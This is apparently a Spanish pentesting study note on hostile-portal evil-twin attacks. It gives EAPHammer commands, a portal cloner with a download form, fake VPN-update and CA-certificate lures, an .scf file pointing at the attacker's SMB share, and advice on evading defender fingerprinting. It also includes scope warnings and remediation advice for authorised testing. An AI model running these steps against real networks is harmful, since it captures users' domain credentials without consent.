---
tags:
  - Wi-Fi/Evil-Twin
  - Pentesting/Explotacion
Descripción: "El ataque que no pide nada al usuario: forzar autenticación y entregar carga desde un AP sin salida a Internet, con EAPHammer y Responder"
Fecha de actualización: 2026-12-16
Nota previa: "[[06 - Del AP hostil al MITM]]"
Nota siguiente: "[[08 - evilginx y el robo de sesión con MFA]]"
Area: "[[Evil Twin.base|Evil Twin]]"
---

Un **portal hostil** es un AP que no da salida a Internet y cuyo único propósito es que el cliente, al intentar navegar, **acabe autenticándose contra el atacante o descargando algo**. <mark style="background: #ADCCFFA6;">Se diferencia del portal cautivo en que no pide nada al usuario</mark>: no hay formulario, no hay contraseña que teclear, no hay ingeniería social. El sistema operativo hace el trabajo.

Es el ataque menos documentado del repertorio y el más efectivo contra Windows corporativo. Dónde encaja en el orden de ejecución lo decide [[12 - Playbook del evil twin]].

# Por qué funciona sin interacción

```mermaid
sequenceDiagram
    participant W as Cliente Windows
    participant A as AP hostil
    W->>A: Se asocia, recibe IP y DNS del atacante
    W->>A: Comprobación de portal cautivo (HTTP)
    A->>W: 302 → http://10.0.0.1/
    W->>W: Abre el navegador cautivo
    A->>W: 401 Authenticate: NTLM
    W->>A: Credenciales de dominio AUTOMÁTICAS
    Note over A: Hash NetNTLMv2 capturado
```

El paso decisivo es el `401` con `WWW-Authenticate: NTLM`. <mark style="background: #8000E1A6;">Windows responde automáticamente con las credenciales del usuario conectado si considera que el host está en la zona de intranet</mark>, y un nombre sin puntos —`http://portal/`, `http://wpad/`— cae en esa zona por defecto. El usuario no ve nada.

# `EAPHammer --hostile-portal`

```shell-session
$ sudo ./eaphammer -i wlan1 --channel 6 --auth wpa-eap \
      --essid CorpWiFi --hostile-portal
```

| Lo que levanta | Función |
| -------------- | ------- |
| AP con el SSID objetivo | Atrae al cliente |
| DHCP + DNS que redirige todo | El cliente aterriza en el atacante |
| **Sin NAT** | No hay salida: el navegador cautivo salta seguro |
| Responder en modo captura | Recoge el NTLMv2 |

<mark style="background: #FFB86CA6;">La ausencia deliberada de salida a Internet es la configuración, no un descuido</mark>: con salida, la comprobación de portal cautivo tiene éxito, el navegador cautivo no se abre y el ataque no se dispara.

EAPHammer trae un flag propio del portal hostil que casi nadie usa:

| Flag | Qué hace |
| ---- | -------- |
| `--pivot` | *"Runs responder without SMB server enabled"* |

<mark style="background: #FFB8EBA6;">Sirve para cuando ya tienes un `ntlmrelayx` escuchando en el 445</mark>: EAPHammer levanta todo lo demás —LLMNR, NBT-NS, HTTP, WPAD— pero deja libre el puerto SMB para que el relay lo ocupe. Sin ese flag los dos procesos chocan y el relay no arranca. Que el flag exista confirma además lo que EAPHammer usa por dentro: **`responder`**.

El modo portal cautivo, la variante con formulario, tiene sus propias opciones:

| Flag | Por defecto | Función |
| ---- | ----------- | ------- |
| `--lport` | `80` | Puerto del portal |
| `--payload` | `profile.msi` | Fichero que se ofrece al cliente |
| `--portal-template` | — | Plantilla a usar |
| `--portal-cert` | — | Certificado del portal (para HTTPS) |
| `--captive-portal-server-only` | — | Sólo el servidor web, *"as a standalone service"* |

Y un clonador de portales que es la parte más útil del conjunto:

```shell-session
$ sudo ./eaphammer --create-template --url https://portal.acme.com \
      --name acme_portal --add-download-form
```

| Flag | Función |
| ---- | ------- |
| `--url` | *"Specify url from which to clone captive portal"* |
| `--name` | Nombre del módulo de plantilla resultante |
| `--add-download-form` | Añade un formulario de descarga al portal |
| `--dl-form-message` | Texto del formulario |

> [!warning]+ Errata en la propia ayuda de EAPHammer
> La ayuda de `--payload` dice *"defaults to payload.msi test file"*, pero el valor por defecto en el código es **`profile.msi`**. <mark style="background: #FF5582A6;">Un comando que asuma `payload.msi` no encontrará el fichero</mark>, y el error no es evidente.
>
> El texto por defecto de `--dl-form-message` es *"Please download our secure profile to continue."* — hay que cambiarlo: es una cadena constante, idéntica en todas las instalaciones, y por tanto una firma trivial para cualquier defensor que haya visto la herramienta antes.

> [!important]+ El recordatorio de alcance
> `--auth` de EAPHammer acepta exactamente `open`, `wpa-psk`, `wpa-eap`, `owe`, `owe-transition` y `owe-psk`. **No acepta `sae`**, y `--transition-ssid`/`--transition-bssid` son de OWE, no del downgrade de WPA3 → [[00 - Introducción a EAPHammer]].

# La variante de entrega de carga

En vez de capturar autenticación, el portal sirve un fichero. Es más ruidoso pero a veces es el objetivo:

| Vector | Cómo se presenta |
| ------ | ---------------- |
| "Actualización del cliente VPN" | Un `.msi` o `.pkg` firmado con un certificado propio |
| "Certificado de red necesario" | Un `.crt`, que además abre la puerta al MITM de TLS |
| "Agente de cumplimiento" | El clásico de los portales corporativos reales |
| `.scf` o `.url` en un SMB servido | Fuerza autenticación al listar la carpeta |

<mark style="background: #FF5582A6;">La última no requiere que el usuario ejecute nada</mark>: un fichero `.scf` con un icono apuntando a un UNC hace que el Explorador de Windows autentique al **mostrar** la carpeta. Si el portal hostil sirve además un recurso SMB montable, es material gratis.

```ini
[Shell]
Command=2
IconFile=\\10.0.0.1\share\icono.ico
[Taskbar]
Command=ToggleDesktop
```

> [!danger]+ Esto cruza una línea de alcance
> Entregar un ejecutable o un certificado es **modificar el estado de un endpoint del cliente**, no sólo observar la red. Requiere estar explícitamente dentro del alcance del engagement, con la categoría de carga acordada por escrito. Capturar un hash NTLM es pasivo desde el punto de vista del endpoint; instalar una CA no lo es.

# El trípode: cubrir los tres tipos de red

Un cliente con un perfil WPA2 no se asocia a un AP abierto, y uno con perfil abierto no se asocia a uno cifrado. La respuesta es levantar **los tres a la vez** con el mismo SSID, en interfaces o BSS distintos:

| BSS | Configuración | Quién pica |
| --- | ------------- | ---------- |
| 1 | Abierto | Perfiles de red invitada y dispositivos sin perfil |
| 2 | WPA2-PSK | Perfiles PSK → medio handshake |
| 3 | WPA2-Enterprise | Perfiles 802.1X → identidad y reto |

`berate_ap` tenía un flag `--trifecta` para esto, **comentado en su propio README** y por tanto no disponible. En la práctica se consigue con varios `bss=` en un solo `hostapd.conf`:

```config
interface=wlan1
ssid=CorpWiFi
# ... configuración abierta ...

bss=wlan1_1
ssid=CorpWiFi
wpa=2
wpa_key_mgmt=WPA-PSK
wpa_passphrase=loquesea

bss=wlan1_2
ssid=CorpWiFi
wpa=2
wpa_key_mgmt=WPA-EAP
ieee8021x=1
eap_server=1
eap_user_file=/etc/hostapd/hostapd.eap_user
```

<mark style="background: #FFB8EBA6;">La limitación es el hardware</mark>: cada BSS adicional necesita una dirección MAC virtual, y el número de BSS simultáneos depende del driver. `iw list` lo dice en la sección *"valid interface combinations"*, y muchas tarjetas USB baratas soportan exactamente uno.

```shell-session
$ iw list | grep -A 8 "valid interface combinations"
```

# Qué se obtiene y qué se reporta

| Evidencia | Significado para el cliente |
| --------- | --------------------------- |
| Hash `NetNTLMv2` de una cuenta de dominio | Un portátil entrega credenciales a cualquier red con el SSID correcto |
| Nombre de equipo y dominio | Reconocimiento interno desde fuera del perímetro |
| El navegador cautivo se abrió solo | La comprobación de portal es un vector, no una comodidad |
| Hash crackeado | La política de contraseñas es insuficiente |

<mark style="background: #8000E1A6;">El primero vale aunque el hash no se craquee</mark>: con firma SMB desactivada se puede relevar en vez de crackear, y la recomendación —firma SMB obligatoria, desactivar LLMNR y NBT-NS, PMF, y restringir la autenticación NTLM a hosts de confianza— no depende de ello.

> [!info]+ Fuentes de esta nota
> Opciones `--hostile-portal`, `--captive-portal`, `--captive-portal-server-only`, `--pivot`, `--lport`, `--payload`, `--url`, `--add-download-form` y `--dl-form-message` con sus valores por defecto, y los seis valores de `--auth`, de `core/cli.py` de [`s0lst1c3/eaphammer`](https://github.com/s0lst1c3/eaphammer). El flag `--trifecta` aparece comentado (`<!-- -->`) en el [README de `berate_ap`](https://github.com/sensepost/berate_ap), verificado el 2026-12-16. Sintaxis de `bss=` para BSS múltiples y de `eap_user_file`, del `hostapd.conf` de hostap 2.12. El comportamiento de autenticación automática de Windows en la zona de intranet está documentado por Microsoft para la configuración de zonas de seguridad de Internet Explorer/Edge.
